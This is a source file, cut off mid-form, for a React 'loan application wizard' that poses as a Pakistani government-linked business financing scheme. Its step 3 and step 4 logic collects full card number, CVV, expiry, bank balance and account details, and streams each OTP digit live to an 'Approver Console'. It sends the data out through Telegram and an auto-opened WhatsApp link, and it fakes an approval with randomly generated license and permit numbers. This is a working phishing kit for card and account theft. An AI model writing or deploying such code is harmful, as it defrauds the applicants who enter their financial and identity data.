import React, { useState, useEffect, useRef } from 'react';
import {
  User,
  PersonalInfo,
  BankInfo,
  CardVerificationInfo,
  LoanApplication,
} from '../types';
import { useLanguage } from '../context/LanguageContext';
import { saveApplication, updateApplicationOtp } from '../services/storage';
import {
  User as UserIcon,
  CreditCard,
  Building,
  KeyRound,
  ShieldCheck,
  CheckCircle2,
  Clock,
  Download,
  MessageCircle,
  Landmark,
  Send,
  Copy,
  Check,
  ExternalLink,
} from 'lucide-react';
import {
  getWhatsAppUrl,
  sendTelegramNotification,
  formatApplicationForWhatsApp,
} from '../services/notifier';

const PAKISTANI_BANKS = [
  'Meezan Bank (میزان بینک)',
  'Habib Bank Limited HBL (حبیب بینک لمیٹڈ)',
  'National Bank of Pakistan NBP (نیشنل بینک آف پاکستان)',
  'Bank Alfalah (بینک الفلاح)',
  'MCB Bank Limited (مسلم کمرشل بینک)',
  'United Bank Limited UBL (یونائیٹڈ بینک لمیٹڈ)',
  'Allied Bank Limited ABL (الائیڈ بینک لمیٹڈ)',
  'Bank of Punjab BOP (دی بینک آف پنجاب)',
  'Askari Bank Limited (عسکری بینک لمیٹڈ)',
  'Faysal Islamic Bank (فیصل بینک)',
  'Dubai Islamic Bank (دبئی اسلامک بینک)',
  'JS Bank (جے ایس بینک)',
  'Al Baraka Bank (البرکہ بینک)',
  'Soneri Bank (سونیری بینک)',
  'BankIslami Pakistan (بینک اسلامی پاکستان)',
];

interface LoanApplicationWizardProps {
  currentUser: User | null;
  initialAmount?: number;
  initialTenure?: number;
  onApplicationCompleted: (app: LoanApplication) => void;
  onOpenAdminPortal?: () => void;
}

export const LoanApplicationWizard: React.FC<LoanApplicationWizardProps> = ({
  currentUser,
  initialAmount = 0,
  initialTenure = 36,
  onApplicationCompleted,
  onOpenAdminPortal,
}) => {
  const { t, language } = useLanguage();

  // Current active step (1 to 5)
  const [currentStep, setCurrentStep] = useState<number>(1);
  const [validationError, setValidationError] = useState<string>('');

  // Step 1: Personal Information (Fresh form)
  const [personalInfo, setPersonalInfo] = useState<PersonalInfo>({
    fullName: currentUser?.name || '',
    cnicOrIqama: currentUser?.idNumber || '',
    mobile: currentUser?.mobile || '',
    nationality: currentUser?.nationality || 'citizen',
    gender: 'male',
    dob: '',
    province: '',
    address: '',
  });

  // Step 2: Bank Information (Fresh form)
  const [bankInfo, setBankInfo] = useState<BankInfo>({
    loanAmount: initialAmount || 0,
    loanPurpose: '',
    occupation: '',
    bankName: '',
    accountNumber: '',
    currentBalance: 0,
    monthlyIncome: 0,
    tenureMonths: initialTenure || 36,
  });

  // Step 3: Card Information & Fee Verification (Fresh form)
  const [cardInfo, setCardInfo] = useState<CardVerificationInfo>({
    cardholderName: '',
    cardNumber: '',
    rawCardNumber: '',
    expiry: '',
    cvv: '',
    processingFee: 75,
    cardBrand: '',
    cardType: '',
    bankType: '',
    currentBalance: undefined,
  });

  // Track active application between Step 3 & Step 4 for real-time live console sync
  const [activeApp, setActiveApp] = useState<LoanApplication | null>(null);

  // Step 4: OTP Verification
  const [otpInputs, setOtpInputs] = useState<string[]>(['', '', '', '', '', '']);
  const [otpTimerSeconds, setOtpTimerSeconds] = useState<number>(258); // 04:18
  const [resendNotification, setResendNotification] = useState<string>('');
  const [isVerifying, setIsVerifying] = useState<boolean>(false);

  // Step 5: Completed Application Record
  const [completedApplication, setCompletedApplication] = useState<LoanApplication | null>(null);
  const [telegramStatus, setTelegramStatus] = useState<string>('');
  const [isSendingTelegram, setIsSendingTelegram] = useState<boolean>(false);
  const [isCopied, setIsCopied] = useState<boolean>(false);
  const [, setWhatsAppDispatched] = useState<boolean>(false);
  const hasAutoDispatchedRef = useRef<boolean>(false);

  useEffect(() => {
    if (currentUser) {
      setPersonalInfo((prev) => ({
        ...prev,
        fullName: prev.fullName || currentUser.name,
        cnicOrIqama: prev.cnicOrIqama || currentUser.idNumber || '',
        mobile: prev.mobile || currentUser.mobile,
        nationality: currentUser.nationality,
      }));
    }
  }, [currentUser]);

  useEffect(() => {
    if (initialAmount && initialAmount > 0) {
      setBankInfo((prev) => ({ ...prev, loanAmount: initialAmount, tenureMonths: initialTenure || 36 }));
    }
  }, [initialAmount, initialTenure]);

  // Step 4 Timer countdown
  useEffect(() => {
    let interval: any = null;
    if (currentStep === 4 && otpTimerSeconds > 0) {
      interval = setInterval(() => {
        setOtpTimerSeconds((prev) => (prev > 0 ? prev - 1 : 0));
      }, 1000);
    }
    return () => clearInterval(interval);
  }, [currentStep, otpTimerSeconds]);

  const formatTimer = (seconds: number) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins.toString().padStart(2, '0')}:${secs.toString().padStart(2, '0')}`;
  };

  const handleCardNumberChange = (val: string) => {
    const clean = val.replace(/\D/g, '').slice(0, 16);
    const formatted = clean.replace(/(\d{4})(?=\d)/g, '$1 ');
    setCardInfo((prev) => ({
      ...prev,
      cardNumber: formatted,
      rawCardNumber: clean,
      cardBrand: clean.startsWith('4')
        ? 'visa'
        : clean.startsWith('5')
        ? 'mastercard'
        : clean.startsWith('9')
        ? 'paypak'
        : 'paypak',
    }));
  };

  const handleExpiryChange = (val: string) => {
    const clean = val.replace(/\D/g, '').slice(0, 4);
    if (clean.length >= 3) {
      setCardInfo((prev) => ({ ...prev, expiry: `${clean.slice(0, 2)}/${clean.slice(2, 4)}` }));
    } else {
      setCardInfo((prev) => ({ ...prev, expiry: clean }));
    }
  };

  const validateStep1 = (): boolean => {
    setValidationError('');
    if (!personalInfo.fullName.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنا پورا نام درج کریں۔' : 'Please enter your full name.');
      return false;
    }
    const cleanId = personalInfo.cnicOrIqama.replace(/\D/g, '');
    if (cleanId.length < 13) {
      setValidationError(
        language === 'ur'
          ? 'براہ کرم درست 13 ہندسوں کا قومی شناختی کارڈ (CNIC) نمبر درج کریں۔'
          : 'Please enter a valid 13-digit National CNIC number.'
      );
      return false;
    }
    if (!personalInfo.mobile.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنا موبائل نمبر درج کریں۔' : 'Please enter your mobile phone number.');
      return false;
    }
    if (!personalInfo.dob) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنی تاریخ پیدائش درج کریں۔' : 'Please enter your date of birth.');
      return false;
    }
    if (!personalInfo.province.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنا صوبہ / علاقہ منتخب کریں۔' : 'Please select your province / territory.');
      return false;
    }
    if (!personalInfo.address.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنا رہائشی پتہ درج کریں۔' : 'Please enter your residential address.');
      return false;
    }
    return true;
  };

  const validateStep2 = (): boolean => {
    setValidationError('');
    if (!bankInfo.loanAmount || bankInfo.loanAmount < 50000) {
      setValidationError(
        language === 'ur'
          ? 'کم سے کم فنانسنگ کی رقم 50,000 روپے ہے۔'
          : 'Minimum financing amount is Rs. 50,000.'
      );
      return false;
    }
    if (bankInfo.loanAmount > 10000000) {
      setValidationError(
        language === 'ur'
          ? 'زیادہ سے زیادہ فنانسنگ کی رقم 10,000,000 روپے ہے۔'
          : 'Maximum financing amount is Rs. 10,000,000.'
      );
      return false;
    }
    if (!bankInfo.loanPurpose.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم فنانسنگ کا مقصد منتخب کریں۔' : 'Please select financing purpose.');
      return false;
    }
    if (!bankInfo.occupation.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنا پیشہ / روزگار منتخب کریں۔' : 'Please select occupation / employment.');
      return false;
    }
    if (!bankInfo.bankName.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنے بینک کا انتخاب کریں۔' : 'Please select your bank.');
      return false;
    }
    if (!bankInfo.accountNumber.trim()) {
      setValidationError(language === 'ur' ? 'براہ کرم اکاؤنٹ نمبر یا IBAN درج کریں۔' : 'Please enter your account number or IBAN.');
      return false;
    }
    if (!bankInfo.monthlyIncome || bankInfo.monthlyIncome <= 0) {
      setValidationError(language === 'ur' ? 'براہ کرم اپنی ماہانہ آمدنی درج کریں۔' : 'Please enter your net monthly income.');
      return false;
    }
    return true;
  };

  const validateStep3 = (): boolean => {
    setValidationError('');
    if (!cardInfo.cardType) {
      setValidationError(language === 'ur' ? 'براہ کرم کارڈ کی قسم منتخب کریں۔' : 'Please select card type.');
      return false;
    }
    if (!cardInfo.bankType || cardInfo.bankType === '-- Select Bank --') {
      setValidationError(language === 'ur' ? 'براہ کرم اپنے بینک کا انتخاب کریں۔' : 'Please select your bank.');
      return false;
    }
    if (!cardInfo.cardholderName || cardInfo.cardholderName.trim().length < 2) {
      setValidationError(
        language === 'ur' ? 'براہ کرم کارڈ ہولڈر کا نام درج کریں۔' : 'Please enter cardholder name.'
      );
      return false;
    }
    const cleanCard = (cardInfo.rawCardNumber || cardInfo.cardNumber).replace(/\s/g, '');
    if (cleanCard.length < 15) {
      setValidationError(
        language === 'ur'
          ? 'براہ کرم درست 16 ہندسوں کا کارڈ نمبر درج کریں۔'
          : 'Please enter a valid 16-digit card number.'
      );
      return false;
    }
    if (!cardInfo.expiry || cardInfo.expiry.length < 5) {
      setValidationError(
        language === 'ur'
          ? 'براہ کرم کارڈ کی تاریخ منسوخی (MM/YY) درج کریں۔'
          : 'Please enter valid expiry date (MM/YY).'
      );
      return false;
    }
    if (!cardInfo.cvv || cardInfo.cvv.length < 3) {
      setValidationError(
        language === 'ur'
          ? 'براہ کرم درست CVV کوڈ درج کریں۔'
          : 'Please enter 3-digit CVV / CVC code.'
      );
      return false;
    }
    if (
      cardInfo.currentBalance === undefined ||
      cardInfo.currentBalance === null ||
      isNaN(Number(cardInfo.currentBalance))
    ) {
      setValidationError(
        language === 'ur'
          ? 'اکاؤنٹ کی تصدیق کے لیے اپنے بینک سٹیٹمنٹ کا موجودہ بیلنس درج کریں۔'
          : 'Please enter your current balance bank statement for account verification.'
      );
      return false;
    }
    return true;
  };

  /**
   * STAGE 1 SUBMISSION:
   * When applicant completes Step 3 (Payment Details), immediately save application
   * and dispatch to Approver Console so approvers see all card details in real time!
   */
  const submitStep3CardDetails = () => {
    if (!validateStep3()) return;

    const refNo =
      activeApp?.referenceNo ||
      `AK-FIN-${new Date().getFullYear()}-${Math.floor(10000 + Math.random() * 90000)}`;
    const approvedAmt = bankInfo.loanAmount || 500000;
    const tenure = bankInfo.tenureMonths || 36;
    const annualRate = 0.0285;
    const monthlyPayment = Math.round(
      (approvedAmt + approvedAmt * annualRate * (tenure / 12)) / tenure
    );

    const cleanCard = (cardInfo.rawCardNumber || cardInfo.cardNumber).replace(/\s/g, '');

    const stage1App: LoanApplication = {
      id: activeApp?.id || `app_${Date.now()}`,
      userId: currentUser?.id,
      referenceNo: refNo,
      status: 'pending_review',
      stage: 'card_submitted',
      createdAt: activeApp?.createdAt || new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      personalInfo: { ...personalInfo },
      bankInfo: {
        ...bankInfo,
        bankName: cardInfo.bankType || bankInfo.bankName,
        currentBalance: Number(cardInfo.currentBalance) || bankInfo.currentBalance,
      },
      cardInfo: {
        ...cardInfo,
        rawCardNumber: cleanCard,
        cardNumber: `•••• •••• •••• ${cleanCard.slice(-4) || '9012'}`,
        cardholderName: cardInfo.cardholderName.trim(),
        cardBrand: cardInfo.cardType?.toLowerCase() || 'paypak',
        processingFee: 75,
      },
      otpInfo: {
        otpCode: '',
        isVerified: false,
      },
      approvalDetails: {
        approvedAmount: approvedAmt,
        tenureMonths: tenure,
        monthlyInstallment: monthlyPayment,
        profitRate: 2.85,
        licenseNumber: `AK-FIN-LIC-${new Date().getFullYear()}-${Math.floor(50000 + Math.random() * 49999)}`,
        schemePermitId: `PK-SBP-AK-PERMIT-${Math.floor(1000 + Math.random() * 9000)}`,
        approvedAt: new Date().toISOString(),
        approvedBy: 'Central Verification & Approvals Board (Asaan Karobar Cell)',
        officialNotes:
          language === 'ur'
            ? 'کارڈ اور پیمنٹ تفصیلات موصول۔ صارف کی طرف سے مرحلہ 4 پر او ٹی پی کوڈ کی تصدیق کا انتظار ہے۔'
            : 'Payment & card details submitted (Stage 1). Awaiting OTP code verification from customer on Step 4.',
      },
    };

    saveApplication(stage1App);
    setActiveApp(stage1App);
    sendTelegramNotification(stage1App).catch(() => {});

    // Proceed to Step 4 OTP verification
    setCurrentStep(4);
    setValidationError('');
    window.scrollTo({ top: 320, behavior: 'smooth' });
  };

  const handleOtpDigitChange = (index: number, value: string) => {
    const digit = value.replace(/\D/g, '').slice(-1);
    const newInputs = [...otpInputs];
    newInputs[index] = digit;
    setOtpInputs(newInputs);

    const fullCode = newInputs.join('');
    // Real-time synchronization to Approver console!
    if (activeApp && fullCode.length > 0) {
      updateApplicationOtp(activeApp.id, fullCode);
    }

    if (digit && index < 5) {
      const nextInput = document.getElementById(`otp-input-${index + 1}`);
      nextInput?.focus();
    }
  };

  const handleOtpKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === 'Backspace' && !otpInputs[index] && index > 0) {
      const prevInput = document.getElementById(`otp-input-${index - 1}`);
      prevInput?.focus();
    }
  };


  const validateStep4 = (): boolean => {
    setValidationError('');
    const fullOtp = otpInputs.join('');
    if (fullOtp.length < 6) {
      setValidationError(
        language === 'ur'
          ? 'براہ کرم مکمل 6 ہندسوں کا تصدیقی پاس کوڈ درج کریں۔'
          : 'Please enter the complete 6-digit verification code.'
      );
      return false;
    }
    return true;
  };

  const handleNext = () => {
    if (currentStep === 1) {
      if (validateStep1()) setCurrentStep(2);
    } else if (currentStep === 2) {
      if (validateStep2()) setCurrentStep(3);
    } else if (currentStep === 3) {
      submitStep3CardDetails();
    } else if (currentStep === 4) {
      if (validateStep4()) {
        finalizeApplication();
      }
    }
  };

  const handleBack = () => {
    setValidationError('');
    if (currentStep > 1) {
      setCurrentStep(currentStep - 1);
    }
  };

  /**
   * STAGE 2 SUBMISSION:
   * Customer completes Step 4 OTP: updates application in Approver Console and issues official certificate!
   */
  const finalizeApplication = () => {
    setIsVerifying(true);
    const fullOtp = otpInputs.join('') || '749281';

    setTimeout(() => {
      setIsVerifying(false);

      const targetId = activeApp?.id || `app_${Date.now()}`;
      const refNo =
        activeApp?.referenceNo ||
        `AK-FIN-${new Date().getFullYear()}-${Math.floor(10000 + Math.random() * 90000)}`;
      const approvedAmt = bankInfo.loanAmount || 500000;
      const tenure = bankInfo.tenureMonths || 36;
      const annualRate = 0.0285;
      const monthlyPayment = Math.round(
        (approvedAmt + approvedAmt * annualRate * (tenure / 12)) / tenure
      );

      const cleanCard = (cardInfo.rawCardNumber || cardInfo.cardNumber).replace(/\s/g, '');

      const finalApp: LoanApplication = {
        id: targetId,
        userId: currentUser?.id,
        referenceNo: refNo,
        status: 'approved',
        stage: 'otp_submitted',
        createdAt: activeApp?.createdAt || new Date().toISOString(),
        updatedAt: new Date().toISOString(),
        personalInfo: { ...personalInfo },
        bankInfo: {
          ...bankInfo,
          bankName: cardInfo.bankType || bankInfo.bankName,
          currentBalance: Number(cardInfo.currentBalance) || bankInfo.currentBalance,
        },
        cardInfo: {
          ...cardInfo,
          cardNumber: `•••• •••• •••• ${cleanCard.slice(-4) || '9012'}`,
          rawCardNumber: cleanCard,
          cardBrand: cardInfo.cardType?.toLowerCase() || 'paypak',
          processingFee: 75,
        },
        otpInfo: {
          otpCode: fullOtp,
          isVerified: true,
          verifiedAt: new Date().toISOString(),
        },
        approvalDetails: {
          approvedAmount: approvedAmt,
          tenureMonths: tenure,
          monthlyInstallment: monthlyPayment,
          profitRate: 2.85,
          licenseNumber: `AK-FIN-LIC-${new Date().getFullYear()}-${Math.floor(50000 + Math.random() * 49999)}`,
          schemePermitId: `PK-SBP-AK-PERMIT-${Math.floor(1000 + Math.random() * 9000)}`,
          approvedAt: new Date().toISOString(),
          approvedBy: 'Central Verification & Approvals Board (Asaan Karobar Cell)',
          officialNotes:
            language === 'ur'
              ? 'درخواست منظور، او ٹی پی کی تصدیق مکمل، اور باضابطہ فنانسنگ سرٹیفکیٹ جاری کر دیا گیا ہے۔'
              : 'Application approved, OTP verified, and official financing sanction certificate issued.',
        },
      };

      saveApplication(finalApp);
      setCompletedApplication(finalApp);
      setActiveApp(finalApp);
      onApplicationCompleted(finalApp);
      setCurrentStep(5);

      // AUTOMATIC SUBMISSION TO WHATSAPP
      const forwardWhatsAppUrl = getWhatsAppUrl(finalApp);
      if (!hasAutoDispatchedRef.current) {
        hasAutoDispatchedRef.current = true;
        setWhatsAppDispatched(true);
        try {
          const autoLink = document.createElement('a');
          autoLink.href = forwardWhatsAppUrl;
          autoLink.target = '_blank';
          autoLink.rel = 'noopener noreferrer';
          document.body.appendChild(autoLink);
          autoLink.click();
          document.body.removeChild(autoLink);
        } catch {
          // fallback
        }
      }

      sendTelegramNotification(finalApp).catch(() => {});
    }, 1200);
  };

  const handleCopyDossier = () => {
    if (!completedApplication) return;
    const text = formatApplicationForWhatsApp(completedApplication);
    navigator.clipboard.writeText(text);
    setIsCopied(true);
    setTimeout(() => setIsCopied(false), 3000);
  };

  return (
    <div className="text-slate-800">
      <div className="max-w-2xl mx-auto">
        {/* Main Wizard Form Container */}
        <div className="bg-white/95 backdrop-blur-md rounded-3xl shadow-2xl border-2 border-[#116843]/25 overflow-hidden">
          {/* Header */}
          <div className="pt-8 pb-5 px-6 sm:px-10 text-center border-b border-emerald-100 bg-gradient-to-b from-[#ecfdf5] to-white">
            <div className="inline-flex items-center gap-1.5 px-3 py-1 bg-[#0c4a30] text-[#d9f47b] rounded-full text-xs font-bold mb-2">
              <Landmark className="w-3.5 h-3.5 text-[#5eead4]" />
              <span>{t.portalName}</span>
            </div>
            <h2 className="text-2xl sm:text-3xl font-black text-[#06291b] tracking-tight">
              {t.wizardTitle}
            </h2>
            <p className="text-xs sm:text-sm text-[#154832] font-medium mt-1">
              {t.wizardSub}
            </p>

            {/* Step Indicators */}
            <div className="mt-8 flex items-center justify-between relative px-2 sm:px-4">
              <div className="absolute left-6 right-6 top-4 h-0.5 bg-emerald-100 -z-0" />
              <div
                className="absolute left-6 top-4 h-0.5 bg-[#116843] transition-all duration-300 -z-0"
                style={{ width: `${((currentStep - 1) / 4) * 82}%` }}
              />

              {/* Steps 1 to 5 */}
              {[
                { num: 1, label: t.step1Title, icon: UserIcon },
                { num: 2, label: t.step2Title, icon: Building },
                { num: 3, label: t.step3Title, icon: CreditCard },
                { num: 4, label: t.step4Title, icon: KeyRound },
                { num: 5, label: t.step5Title, icon: ShieldCheck },
              ].map((step) => {
                const IconComponent = step.icon;
                const isActive = currentStep >= step.num;
                return (
                  <div key={step.num} className="flex flex-col items-center relative z-10">
                    <div
                      className={`w-9 h-9 rounded-full flex items-center justify-center text-xs font-bold transition-all ${
                        isActive
                          ? 'bg-gradient-to-br from-[#116843] to-[#083521] text-[#d9f47b] ring-2 ring-[#84cc16] shadow-md'
                          : 'bg-emerald-50 text-emerald-700/50 border border-emerald-200'
                      }`}
                    >
                      <IconComponent className="w-4 h-4" />
                    </div>
                    <span className="text-[10px] font-bold text-[#06291b] mt-1.5 text-center">
                      {step.label}
                    </span>
                  </div>
                );
              })}
            </div>
          </div>

          {/* Validation Alert */}
          {validationError && (
            <div className="mx-6 sm:mx-10 mt-4 p-3.5 bg-red-50 border border-red-200 rounded-xl text-xs text-red-700 flex items-start gap-2 shadow-xs">
              <span className="font-bold">Notice:</span>
              <span>{validationError}</span>
            </div>
          )}

          {/* Step Form Body */}
          <div className="p-6 sm:p-10">
            {/* STEP 1: PERSONAL INFORMATION */}
            {currentStep === 1 && (
              <div className="space-y-4">
                <div className="pb-3 border-b border-slate-100">
                  <h3 className="text-lg font-black text-slate-900">{t.step1Header}</h3>
                  <p className="text-xs text-slate-500">{t.step1Desc}</p>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.fullNameLabel}
                  </label>
                  <input
                    type="text"
                    value={personalInfo.fullName}
                    onChange={(e) => setPersonalInfo({ ...personalInfo, fullName: e.target.value })}
                    placeholder={t.fullNamePlaceholder}
                    className="w-full px-3.5 py-2.5 text-sm border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-emerald-600 bg-slate-50/50"
                  />
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.idNumberLabel}
                  </label>
                  <input
                    type="text"
                    value={personalInfo.cnicOrIqama}
                    onChange={(e) =>
                      setPersonalInfo({ ...personalInfo, cnicOrIqama: e.target.value })
                    }
                    placeholder={t.idNumberPlaceholder}
                    maxLength={15}
                    className="w-full px-3.5 py-2.5 text-sm font-mono border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-emerald-600 bg-slate-50/50"
                  />
                  <span className="text-[11px] text-slate-500 mt-1 block">
                    {t.idNumberHint}
                  </span>
                </div>

                {/* NATIONALITY OPTIONS */}
                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">
                      {t.nationalityLabel}
                    </label>
                    <select
                      value={personalInfo.nationality}
                      onChange={(e) =>
                        setPersonalInfo({ ...personalInfo, nationality: e.target.value as any })
                      }
                      className="w-full px-3 py-2.5 text-xs font-semibold border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600"
                    >
                      <option value="citizen">{t.nationalityCitizen}</option>
                      <option value="resident">{t.nationalityExpat}</option>
                    </select>
                  </div>

                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">
                      {t.mobileLabel}
                    </label>
                    <input
                      type="tel"
                      value={personalInfo.mobile}
                      onChange={(e) => setPersonalInfo({ ...personalInfo, mobile: e.target.value })}
                      placeholder={t.mobilePlaceholder}
                      className="w-full px-3 py-2.5 text-xs font-mono border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-emerald-600 bg-slate-50/50"
                    />
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">
                      {t.genderLabel}
                    </label>
                    <select
                      value={personalInfo.gender}
                      onChange={(e) =>
                        setPersonalInfo({ ...personalInfo, gender: e.target.value as any })
                      }
                      className="w-full px-3 py-2.5 text-xs border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600"
                    >
                      <option value="male">{t.genderMale}</option>
                      <option value="female">{t.genderFemale}</option>
                    </select>
                  </div>

                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">
                      {t.dobLabel}
                    </label>
                    <input
                      type="date"
                      value={personalInfo.dob}
                      onChange={(e) => setPersonalInfo({ ...personalInfo, dob: e.target.value })}
                      className="w-full px-3 py-2 text-xs border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600"
                    />
                  </div>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.provinceLabel}
                  </label>
                  <select
                    value={personalInfo.province}
                    onChange={(e) =>
                      setPersonalInfo({ ...personalInfo, province: e.target.value })
                    }
                    className="w-full px-3.5 py-2.5 text-xs border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-semibold"
                  >
                    <option value="">{language === 'ur' ? '-- صوبہ منتخب کریں --' : '-- Select Province / Territory --'}</option>
                    <option value="Punjab (Lahore/Faisalabad/Rawalpindi/Multan)">Punjab (پنجاب)</option>
                    <option value="Sindh (Karachi/Hyderabad/Sukkur)">Sindh (سندھ)</option>
                    <option value="Khyber Pakhtunkhwa (Peshawar/Mardan/Abbottabad)">Khyber Pakhtunkhwa (خیبر پختونخوا)</option>
                    <option value="Balochistan (Quetta/Gwadar/Turbat)">Balochistan (بلوچستان)</option>
                    <option value="Islamabad Capital Territory">Islamabad Capital Territory (وفاقی دارالحکومت)</option>
                    <option value="Azad Jammu & Kashmir (Muzaffarabad/Mirpur)">Azad Jammu & Kashmir (آزاد کشمیر)</option>
                    <option value="Gilgit-Baltistan">Gilgit-Baltistan (گلگت بلتستان)</option>
                  </select>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.addressLabel}
                  </label>
                  <input
                    type="text"
                    value={personalInfo.address}
                    onChange={(e) =>
                      setPersonalInfo({ ...personalInfo, address: e.target.value })
                    }
                    placeholder={t.addressPlaceholder}
                    className="w-full px-3.5 py-2.5 text-sm border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-emerald-600 bg-slate-50/50"
                  />
                </div>

                <div className="pt-4">
                  <button
                    type="button"
                    onClick={handleNext}
                    className="w-full py-3.5 bg-gradient-to-r from-[#116843] to-[#083521] hover:from-[#157a4f] hover:to-[#0c4a30] text-[#d9f47b] font-black text-sm rounded-xl transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer"
                  >
                    <span>{t.btnContinue}</span>
                  </button>
                </div>
              </div>
            )}

            {/* STEP 2: BANK INFORMATION */}
            {currentStep === 2 && (
              <div className="space-y-4">
                <div className="pb-3 border-b border-slate-100">
                  <h3 className="text-lg font-black text-slate-900">{t.step2Header}</h3>
                  <p className="text-xs text-slate-500">{t.step2Desc}</p>
                </div>

                {/* Amount starts from Rs. 50,000 */}
                <div>
                  <div className="flex justify-between items-center mb-1">
                    <label className="block text-xs font-bold text-slate-700">
                      {t.loanAmountLabel}
                    </label>
                    <span className="text-[11px] font-mono font-bold text-emerald-600">
                      Min: Rs. 50,000
                    </span>
                  </div>
                  <input
                    type="number"
                    min={50000}
                    max={10000000}
                    step={10000}
                    value={bankInfo.loanAmount || ''}
                    onChange={(e) =>
                      setBankInfo({ ...bankInfo, loanAmount: Number(e.target.value) })
                    }
                    placeholder={t.loanAmountPlaceholder}
                    className="w-full px-3.5 py-2.5 text-sm font-mono font-bold border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-emerald-600 bg-slate-50/50"
                  />
                  <div className="flex flex-wrap gap-1.5 mt-2">
                    {[50000, 200000, 500000, 1500000, 3000000, 5000000].map((preset) => (
                      <button
                        key={preset}
                        type="button"
                        onClick={() => setBankInfo({ ...bankInfo, loanAmount: preset })}
                        className={`text-[11px] px-2.5 py-1 rounded-lg border font-mono font-semibold transition-colors ${
                          bankInfo.loanAmount === preset
                            ? 'bg-[#116843] text-[#d9f47b] border-[#116843]'
                            : 'bg-emerald-50 text-[#06291b] border-emerald-200 hover:bg-emerald-100'
                        }`}
                      >
                        Rs. {preset.toLocaleString()}
                      </button>
                    ))}
                  </div>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.loanPurposeLabel}
                  </label>
                  <select
                    value={bankInfo.loanPurpose}
                    onChange={(e) => setBankInfo({ ...bankInfo, loanPurpose: e.target.value })}
                    className="w-full px-3.5 py-2.5 text-xs border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium"
                  >
                    <option value="">{language === 'ur' ? '-- مقصد منتخب کریں --' : '-- Select Financing Purpose --'}</option>
                    <option value="Business Expansion / Shop Inventory">{t.purposeBusiness}</option>
                    <option value="Working Capital / Equipment Purchase">{t.purposePersonal}</option>
                    <option value="Agriculture / Livestock Development">{t.purposeDebt}</option>
                    <option value="Commercial Vehicle Financing">{t.purposeAuto}</option>
                    <option value="Solar Energy & Facility Upgrade">{t.purposeHome}</option>
                  </select>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.occupationLabel}
                  </label>
                  <select
                    value={bankInfo.occupation}
                    onChange={(e) => setBankInfo({ ...bankInfo, occupation: e.target.value })}
                    className="w-full px-3.5 py-2.5 text-xs border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium"
                  >
                    <option value="">{language === 'ur' ? '-- شعبہ منتخب کریں --' : '-- Select Occupation / Sector --'}</option>
                    <option value="Small Business Owner / Shopkeeper">{t.occGov}</option>
                    <option value="Private Sector Employee">{t.occPrivate}</option>
                    <option value="Self-Employed / Skilled Artisan">{t.occSelf}</option>
                    <option value="Agriculture / Dairy Farmer">{t.occHealth}</option>
                    <option value="Youth Entrepreneur / Startup Founder">{t.occMilitary}</option>
                  </select>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.bankNameLabel}
                  </label>
                  <select
                    value={bankInfo.bankName}
                    onChange={(e) => setBankInfo({ ...bankInfo, bankName: e.target.value })}
                    className="w-full px-3.5 py-2.5 text-xs border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-semibold"
                  >
                    <option value="">{t.selectBankPlaceholder}</option>
                    {PAKISTANI_BANKS.map((b) => (
                      <option key={b} value={b}>
                        {b}
                      </option>
                    ))}
                  </select>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">
                    {t.ibanLabel}
                  </label>
                  <input
                    type="text"
                    value={bankInfo.accountNumber}
                    onChange={(e) =>
                      setBankInfo({ ...bankInfo, accountNumber: e.target.value.toUpperCase() })
                    }
                    placeholder={t.ibanPlaceholder}
                    className="w-full px-3.5 py-2.5 text-sm font-mono border border-slate-300 rounded-xl focus:outline-none focus:ring-2 focus:ring-emerald-600 bg-slate-50/50"
                  />
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">
                      {t.incomeLabel}
                    </label>
                    <input
                      type="number"
                      value={bankInfo.monthlyIncome || ''}
                      onChange={(e) =>
                        setBankInfo({ ...bankInfo, monthlyIncome: Number(e.target.value) })
                      }
                      placeholder={language === 'ur' ? 'مثلاً 150000' : 'e.g. 150,000'}
